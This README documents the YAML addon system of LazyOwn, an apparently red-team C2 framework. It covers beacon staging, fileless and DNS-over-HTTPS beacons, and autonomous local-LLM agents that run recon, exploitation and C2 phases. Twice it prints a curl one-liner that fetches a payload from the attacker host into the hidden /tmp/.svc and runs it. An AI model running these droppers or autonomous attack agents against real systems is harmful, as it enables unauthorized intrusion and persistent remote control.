# lazyaddons

Declarative tool integration layer for LazyOwn. Each YAML file in this
directory registers an external tool as a first-class CLI command, a pwntomate
job, and an MCP-accessible tool — without touching any Python source.

There are currently 140 addons covering C2 frameworks, shellcode loaders,
exploitation tools, scanners, AI agents, and post-exploitation utilities.

## How it works

At startup, `lazyown.py` scans `lazyaddons/*.yaml` and auto-generates a
`do_<name>` command for each enabled addon. The command:
1. Clones the repo from `repo_url` to `install_path` if not present.
2. Runs `install_command` if the install path is a fresh clone.
3. Substitutes `{param}` tokens with values from `payload.json` and CLI args.
4. Executes `execute_command` inside `install_path`.
5. If `lazycommand` is defined, prints it as the command to run on the target.

## YAML schema

### Required fields

```yaml
name: shortname              # CLI verb: do_shortname, also the tab-complete entry
description: |               # Shown by help <name>; multi-line allowed
  What the tool does.
enabled: true                # false to skip at startup without deleting the file
tool:
  name: Display Name
  repo_url: https://github.com/user/repo.git
  install_path: external/.exploit/toolname
  execute_command: ./tool --option {param}
category: "10. Command & Control"   # Must match an existing CLI category
```

### Optional fields

```yaml
author: Author Name
version: "1.0"
os: linux                    # MITRE platform the addon targets (see table below)
trigger:                     # nmap service names that auto-suggest this addon
  - microsoft-ds
  - ldap
params:
  - name: lhost
    type: string
    required: true
    description: Attacker IP passed to the tool.
  - name: lport
    type: string
    required: false
    description: Listener port.
tool:
  install_command: make        # Run once after cloning; skip if empty
  download_file: /tmp/.svc     # Path on target where the payload lands
  lazycommand: |               # Command to run on the target
    curl -sk "http://{lhost}:{lport}/payload" -o /tmp/.svc && chmod +x /tmp/.svc && /tmp/.svc &
```

### `os` field — MITRE ATT&CK platform

Declares the victim platform the addon targets. Consumed by `do_explore`,
`do_recommend_next`, and `do_suggest_next` to filter out addons that
cannot run against the active engagement. Accepted values:

| Value | Meaning |
|-------|---------|
| `any` | Operator-side / cross-platform (default) — never filtered out |
| `linux` | Linux victims (ELF, kernel exploits, native loaders) |
| `windows` | Windows victims (PE/DLL, BOFs, PowerShell payloads) |
| `macos` | macOS victims |
| `network` | Network appliances / protocol-level attacks |
| `containers` | Docker / Kubernetes targets |
| `saas` | SaaS abuse (Office 365, GitHub, etc.) |
| `iaas` | Cloud control planes (AWS, Azure, GCP) |

Unknown values fall back to `any` with a warning at load time.

### `trigger` field — nmap service auto-suggest

List of nmap service names (e.g. `microsoft-ds`, `http`, `ldap`) that
should cause the exploration engine to surface this addon when those
services appear in a `sessions/scan_*.nmap.xml`. Special values:

- `[all]` — match every discovered service (broad scanners).
- `[]` or omitted — addon is never auto-suggested by service discovery
  (manual / strategic tools, AI agents, frameworks).

The matcher is case-insensitive. Triggers do not fabricate evidence:
only declare services the addon genuinely operates against.

### Parameter substitution tokens

| Token | Value source |
|-------|-------------|
| `{lhost}` | `payload.json["lhost"]` |
| `{lport}` | `payload.json["lport"]` |
| `{rhost}` | `payload.json["rhost"]` |
| `{rport}` | `payload.json["rport"]` |
| `{domain}` | `payload.json["domain"]` |
| `{c2_port}` | `payload.json["c2_port"]` |
| `{<key>}` | Any key present in `payload.json` or `params/*.yaml` |

### Shared parameters: declare once, reuse everywhere

Never brand a token after the tool that first needed it. A knob that more
than one addon could use is declared **once** in the shared parameter
registry and then referenced by every addon:

```bash
param create c2_profile --kind string --default "default" --desc "C2 profile name"
# or: lazy_orchestrator -> Params tab -> a
```

The registry stores the declaration as data in `params/operator.yaml`
(`core/param_registry.py` owns the CRUD), so the payload schema and the
addon-creator validator pick the key up automatically — no edit to
`core/payload_schema.py`, `lazyc2/addon_creator.py` or the skill key list.
The same registry backs the `param` shell command and the orchestrator tab.

Naming rules:

- Name the **concept**, not the tool: `url`, `target`, `path`, `profile`,
  `exploit_profile`, `outputdir`, `data`.
- `php2shell_url` is a defect; `url` (builtin) or a shared `exploit_profile`
  is the fix.
- A parameter that only one addon understands may stay in that addon's
  `params:` block.

### Install path convention

All addon repos clone under `external/.exploit/<name>`. This keeps vendored
code out of the project root and under a consistent path that `.gitignore`
excludes.

## Beacon addons

The beacon family follows a specific build-and-stage pattern:

```yaml
tool:
  install_command: make
  execute_command: >
    git restore . ; git pull ; make &&
    cp binary ../../../sessions/binary &&
    echo "staged at sessions/binary"
  lazycommand: >
    curl -sk "http://{lhost}:{lport}/binary" -o /tmp/.svc &&
    chmod +x /tmp/.svc && /tmp/.svc &
```

The `git restore . ; git pull` before `make` ensures a fresh build. The binary
stages to `sessions/` for delivery through the C2 file endpoint. Disk-based
beacons (Windows `beacon`) keep the curl+chmod delivery; the fileless Linux
beacon (`blacksandbeacon`) stages a base64 stager that fetches the ELF and
config over the `/s/` implant channel and execveats the beacon from an
anonymous memfd — nothing touches the target disk.

Current beacon addons:
- `beacon.yaml` — Windows C beacon with Early Bird APC injection and BOF support
- `blacksandbeacon.yaml` — Linux fileless C beacon (memfd staging) with in-memory RunELF BOF support and the BlackWraith v4 compile-on-victim variant (sealed CVM slots, direct syscalls, optional masquerade/self-delete and state sealing)
- `blacksandbeacon_bof.yaml` — Linux BOF builder companion (make bofs -> sessions/temp_uploads/bofs)
- `doh_beacon_addon.yaml` — LazyOwn DNS-over-HTTPS Python beacon (public DoH resolvers, Fernet payloads, DGA rotation, rotating URIs/UA pool)

## OpenCode autonomous agent addons

The `opencode_*` family launches the opencode CLI non-interactively
(`opencode run --auto`) with the local `ollama/qwen3.8:27b-c16k` model to drive
the LazyOwn MCP server autonomously. Each addon is a phase-focused agent; the
operator task is appended to the agent prompt as CLI arguments.

```
(LazyOwn) > opencode_agent "recon 10.10.10.5 and report findings"
(LazyOwn) > opencode_recon
(LazyOwn) > opencode_exploit "target the web service on 8080"
(LazyOwn) > opencode_c2 "stage the beacon and verify callback"
(LazyOwn) > opencode_report
```

Infrastructure required (already configured in this repo):

- `opencode.json` (project root) — registers the `lazyown` MCP server for
  opencode. `minios` is disabled project-wide so autonomous runs are not slowed
  by its timeout.
- `skills/lazyown_mcp_opencode.py` — curated 15-tool MCP bridge with short names
  (`sitrep`, `run`, `facts`, ...) proxying to the full 148-tool server. Local
  models mishandle the long `lazyown_lazyown_*` names and large catalogs.
- `qwen3.8:27b-c16k` — ollama variant of `qwen3.8:27b` with `num_ctx 16384`.
  The stock 4096-token context truncates the opencode system prompt and drops
  the MCP tools from the model's view. Create it with a Modelfile:

  ```dockerfile
  FROM qwen3.8:27b
  PARAMETER num_ctx 16384
  ```
  then `ollama create qwen3.8:27b-c16k -f Modelfile`.

The local 27B model runs mostly on CPU: expect minutes per step, and warm the
model with a first call before long autonomous tasks.

## Category reference

```
01. Recon                 07. Pivoting
02. Scanning              08. Credentials
03. Enumeration           09. Persistence
04. Post-Exploitation     10. Command & Control
05. Exploitation          11. Reporting
06. Privilege Escalation  12. Miscellaneous
```

## Running an addon

```
(LazyOwn) > blacksandbeacon
(LazyOwn) > beacon
(LazyOwn) > toposwarm
```

List all registered addons:

```
(LazyOwn) > list_addons
```

Reload addons without restarting the shell:

```
(LazyOwn) > reload_addons
```

## Creating an addon from a GitHub URL

```
(LazyOwn) > lazyaddon_creator https://github.com/user/tool
```

Fetches repo metadata, infers install and execute commands, and writes the
YAML to `lazyaddons/`.

## Troubleshooting

**Clone fails** — check network access. The URL must end with `.git`.

**Install command fails** — run `cd external/.exploit/<name> && make` manually.
Common causes: missing system packages (`gcc`, `go`, `rust`), wrong make target.

**Parameter not substituted** — verify the key exists in `payload.json`.
Use `assign <key> <value>` from the CLI to set it.

**Command not found after adding YAML** — run `reload_addons` or restart the
shell.

## GUI addons and the Qt path

The `gui` and `gui2` addons boot the PySide6 operator console from a separate
Qt virtualenv. Set `LAZYOWN_QT_SITE_PACKAGES` to that environment's
`site-packages` directory so the addon imports PySide6 without duplicating the
Qt binaries inside `env/`:

```bash
export LAZYOWN_QT_SITE_PACKAGES=/path/to/qt-venv/lib/python3.13/site-packages
```

When the variable is unset the addon runs `python3 -m lazygui` with the
current environment unchanged, so it still works when PySide6 is installed in
the active environment.
